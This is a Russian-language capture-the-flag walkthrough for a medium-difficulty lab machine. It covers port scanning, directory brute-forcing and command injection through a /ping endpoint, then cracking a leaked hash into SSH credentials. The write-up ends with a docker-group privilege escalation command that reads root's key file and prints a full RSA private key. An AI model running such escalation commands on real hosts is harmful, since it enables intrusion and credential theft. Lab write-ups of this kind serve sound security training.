Сложность - средняя.

Итоговая цель - найти первые 9 символов частного SSH-ключа корня пользователя.

Решение:

1.Сканируем порты машины:
```bash
  └─$ nmap -sS -sC -sV -p- -v -n 10.112.179.180
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-12 07:02 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 07:02
  Completed NSE at 07:02, 0.00s elapsed
  Initiating NSE at 07:02
  Completed NSE at 07:02, 0.00s elapsed
  Initiating NSE at 07:02
  Completed NSE at 07:02, 0.00s elapsed
  Initiating Ping Scan at 07:02
  Scanning 10.112.179.180 [4 ports]
  Completed Ping Scan at 07:02, 0.07s elapsed (1 total hosts)
  Initiating SYN Stealth Scan at 07:02
  Scanning 10.112.179.180 [65535 ports]
  Discovered open port 22/tcp on 10.112.179.180
  Discovered open port 21/tcp on 10.112.179.180
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.112.179.180, 16) => Operation not permitted
  Offending packet: TCP 192.168.139.207:56937 > 10.112.179.180:53 S ttl=40 id=9381 iplen=44  seq=156526995 win=1024 <mss 1460>
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.112.179.180, 16) => Operation not permitted
  Offending packet: TCP 192.168.139.207:56939 > 10.112.179.180:53 S ttl=56 id=5345 iplen=44  seq=156658065 win=1024 <mss 1460>
  Discovered open port 31331/tcp on 10.112.179.180
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.112.179.180, 16) => Operation not permitted
  Offending packet: TCP 192.168.139.207:56941 > 10.112.179.180:53 S ttl=42 id=54912 iplen=44  seq=156264855 win=1024 <mss 1460>
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.112.179.180, 16) => Operation not permitted
  Offending packet: TCP 192.168.139.207:56943 > 10.112.179.180:53 S ttl=49 id=59184 iplen=44  seq=156395925 win=1024 <mss 1460>
  Discovered open port 8081/tcp on 10.112.179.180
  Discovered open port 8081/tcp on 10.112.179.180
  Completed SYN Stealth Scan at 07:03, 39.23s elapsed (65535 total ports)
  Initiating Service scan at 07:03
  Scanning 4 services on 10.112.179.180
  Completed Service scan at 07:03, 11.17s elapsed (4 services on 1 host)
  NSE: Script scanning 10.112.179.180.
  Initiating NSE at 07:03
  Stats: 0:00:52 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
  NSE: Active NSE Script Threads: 4 (3 waiting)
  NSE Timing: About 99.30% done; ETC: 07:03 (0:00:00 remaining)
  Completed NSE at 07:03, 3.38s elapsed
  Initiating NSE at 07:03
  Completed NSE at 07:03, 0.78s elapsed
  Initiating NSE at 07:03
  Completed NSE at 07:03, 0.00s elapsed
  Nmap scan report for 10.112.179.180
  Host is up (0.049s latency).
  Not shown: 65530 closed tcp ports (reset)
  PORT      STATE    SERVICE VERSION
  21/tcp    open     ftp     vsftpd 3.0.5
  22/tcp    open     ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   3072 e8:e1:03:7a:5b:d6:d5:3d:b2:3c:fa:4d:cd:13:2e:11 (RSA)
  |   256 5c:14:d8:14:0e:d9:22:c5:ea:a0:12:00:ec:ca:05:36 (ECDSA)
  |_  256 2e:28:e8:3a:ea:8d:a5:57:15:f8:b3:b0:f0:9a:10:c3 (ED25519)
  53/tcp    filtered domain
  8081/tcp  open     http    Node.js Express framework
  |_http-cors: HEAD GET POST PUT DELETE PATCH
  |_http-title: Site doesn't have a title (text/html; charset=utf-8).
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  31331/tcp open     http    Apache httpd 2.4.41 ((Ubuntu))
  |_http-favicon: Unknown favicon MD5: 15C1B7515662078EF4B5C724E2927A96
  |_http-title: UltraTech - The best of technology (AI, FinTech, Big Data)
  | http-methods: 
  |_  Supported Methods: OPTIONS HEAD GET POST
  |_http-server-header: Apache/2.4.41 (Ubuntu)
  Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 07:03
  Completed NSE at 07:03, 0.00s elapsed
  Initiating NSE at 07:03
  Completed NSE at 07:03, 0.00s elapsed
  Initiating NSE at 07:03
  Completed NSE at 07:03, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 54.90 seconds
             Raw packets sent: 66000 (2.904MB) | Rcvd: 65719 (2.629MB)
```
Здесь мы нашли 4 открытых порта - 21, 22, 8081, 31331

2.Сканируем директорию домена 10.112.179.180:8081:
```bash
└─$ sudo gobuster dir --url http://10.112.179.180:8081/ --wordlist /usr/share/wordlists/dirb/common.txt -x txt,php,log,bmp,html -k
[sudo] password for root: 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.112.179.180:8081/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              txt,php,log,bmp,html
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
auth                 (Status: 200) [Size: 39]
ping                 (Status: 500) [Size: 1094]
Progress: 27678 / 27678 (100.00%)
===============================================================
Finished
===============================================================
```
Заходим на /auth:
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/c5f516a7-82bc-4c8c-a311-777e8dcae9f1" />
Заходим на /ping:
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/f3753ad0-b7dd-430f-a65f-b9319b6d5535" />
Здесь пробуем взаимодействовать с поисковой строкой:
http://10.112.179.180:8081/ping?ip=127.0.0.1 => 127.0.0.1
Пробуем посмотреть что есть в директории веб-системы:
<img width="1920" height="947" alt="image" src="https://github.com/user-attachments/assets/0c688c68-1d5a-4ede-9c48-9196212585e7" />
Видим пользователя с логином r00t и с хэшем - f357a0c52799563c7c7b76c1e7543a32.
Закинем на crackstation:
<img width="1920" height="755" alt="2026-09-13_07-26-46" src="https://github.com/user-attachments/assets/576478d9-1be9-446e-aadd-6bc3fde2dfde" />
Теперь вспомним, что у нас есть открытый ssh порт, а теперь ещё и связка r00t:n100906. Зайдём через ssh и посмотрим, кто мы и что имеем/умеем:
```bash
  └─$ ssh r00t@10.112.179.180
  The authenticity of host '10.112.179.180 (10.112.179.180)' can't be established.
  ED25519 key fingerprint is: SHA256:SCM1XamJSUSyii9i8fokRGGdVp7I8rvtpt1gKVCn+mc
  This key is not known by any other names.
  Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
  Warning: Permanently added '10.112.179.180' (ED25519) to the list of known hosts.
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  r00t@10.112.179.180's password: 
  Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.15.0-139-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/pro
  
   System information as of Sat 12 Sep 2026 11:59:45 AM UTC
  
    System load:  0.0                Processes:             123
    Usage of /:   38.4% of 19.51GB   Users logged in:       0
    Memory usage: 37%                IPv4 address for ens5: 10.112.179.180
    Swap usage:   0%
  
   * Ubuntu 20.04 LTS Focal Fossa has reached its end of standard support on 31 Ma
   
     For more details see:
     https://ubuntu.com/20-04
  
  Expanded Security Maintenance for Infrastructure is not enabled.
  
  0 updates can be applied immediately.
  
  80 additional security updates can be applied with ESM Infra.
  Learn more about enabling ESM Infra service for Ubuntu 20.04 at
  https://ubuntu.com/20-04
  
  
  The list of available updates is more than a week old.
  To check for new updates run: sudo apt update
  Your Hardware Enablement Stack (HWE) is supported until April 2025.
  
  
  The programs included with the Ubuntu system are free software;
  the exact distribution terms for each program are described in the
  individual files in /usr/share/doc/*/copyright.
  
  Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
  applicable law.
  
  r00t@ip-10-112-179-180:~$ ls
  r00t@ip-10-112-179-180:~$ ls -la
  total 24
  drwxr-xr-x 3 r00t r00t 4096 Sep 12 11:59 .
  drwxr-xr-x 6 root root 4096 Oct 26  2025 ..
  -rw-r--r-- 1 r00t r00t  220 Apr  4  2018 .bash_logout
  -rw-r--r-- 1 r00t r00t 3771 Apr  4  2018 .bashrc
  drwx------ 2 r00t r00t 4096 Sep 12 11:59 .cache
  -rw-r--r-- 1 r00t r00t  807 Apr  4  2018 .profile
  r00t@ip-10-112-179-180:~$ pwd
  /home/r00t
  r00t@ip-10-112-179-180:/$ whoami
  r00t
  r00t@ip-10-112-179-180:/$ id
  uid=1001(r00t) gid=1001(r00t) groups=1001(r00t),116(docker)
```
Видим 116(docker) и пробуем повысить привилегии при помощи команды с GTFObins:
```bash
r00t@ip-10-112-179-180:/$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED       SIZE
bash         latest    495d6437fc1e   7 years ago   15.8MB
r00t@ip-10-112-179-180:/$ docker run -v /:/mnt --rm -it bash cat /mnt/root/.ssh/id_rsa
ld-----BEGIN RSA PRIVATE KEY-----
MIIEogIBAAKCAQEAuDSna2F3pO8vMOPJ4l2PwpLFqMpy1SWYaaREhio64iM65HSm
sIOfoEC+vvs9SRxy8yNBQ2bx2kLYqoZpDJOuTC4Y7VIb+3xeLjhmvtNQGofffkQA
jSMMlh1MG14fOInXKTRQF8hPBWKB38BPdlNgm7dR5PUGFWni15ucYgCGq1Utc5PP
NZVxika+pr/U0Ux4620MzJW899lDG6orIoJo739fmMyrQUjKRnp8xXBv/YezoF8D
hQaP7omtbyo0dczKGkeAVCe6ARh8woiVd2zz5SHDoeZLe1ln4KSbIL3EiMQMzOpc
jNn7oD+rqmh/ygoXL3yFRAowi+LFdkkS0gqgmwIDAQABAoIBACbTwm5Z7xQu7m2J
tiYmvoSu10cK1UWkVQn/fAojoKHF90XsaK5QMDdhLlOnNXXRr1Ecn0cLzfLJoE3h
YwcpodWg6dQsOIW740Yu0Ulr1TiiZzOANfWJ679Akag7IK2UMGwZAMDikfV6nBGD
wbwZOwXXkEWIeC3PUedMf5wQrFI0mG+mRwWFd06xl6FioC9gIpV4RaZT92nbGfoM
BWr8KszHw0t7Cp3CT2OBzL2XoMg/NWFU0iBEBg8n8fk67Y59m49xED7VgupK5Ad1
5neOFdep8rydYbFpVLw8sv96GN5tb/i5KQPC1uO64YuC5ZOyKE30jX4gjAC8rafg
o1macDECgYEA4fTHFz1uRohrRkZiTGzEp9VUPNonMyKYHi2FaSTU1Vmp6A0vbBWW
tnuyiubefzK5DyDEf2YdhEE7PJbMBjnCWQJCtOaSCz/RZ7ET9pAMvo4MvTFs3I97
eDM3HWDdrmrK1hTaOTmvbV8DM9sNqgJVsH24ztLBWRRU4gOsP4a76s0CgYEA0LK/
/kh/lkReyAurcu7F00fIn1hdTvqa8/wUYq5efHoZg8pba2j7Z8g9GVqKtMnFA0w6
t1KmELIf55zwFh3i5MmneUJo6gYSXx2AqvWsFtddLljAVKpbLBl6szq4wVejoDye
lEdFfTHlYaN2ieZADsbgAKs27/q/ZgNqZVI+CQcCgYAO3sYPcHqGZ8nviQhFEU9r
4C04B/9WbStnqQVDoynilJEK9XsueMk/Xyqj24e/BT6KkVR9MeI1ZvmYBjCNJFX2
96AeOaJY3S1RzqSKsHY2QDD0boFEjqjIg05YP5y3Ms4AgsTNyU8TOpKCYiMnEhpD
kDKOYe5Zh24Cpc07LQnG7QKBgCZ1WjYUzBY34TOCGwUiBSiLKOhcU02TluxxPpx0
v4q2wW7s4m3nubSFTOUYL0ljiT+zU3qm611WRdTbsc6RkVdR5d/NoiHGHqqSeDyI
6z6GT3CUAFVZ01VMGLVgk91lNgz4PszaWW7ZvAiDI/wDhzhx46Ob6ZLNpWm6JWgo
gLAPAoGAdCXCHyTfKI/80YMmdp/k11Wj4TQuZ6zgFtUorstRddYAGt8peW3xFqLn
MrOulVZcSUXnezTs3f8TCsH1Yk/2ue8+GmtlZe/3pHRBW0YJIAaHWg5k2I3hsdAz
bPB7E9hlrI0AconivYDzfpxfX+vovlP/DdNVub/EO7JSO+RAmqo=
-----END RSA PRIVATE KEY-----
```
Нашли)
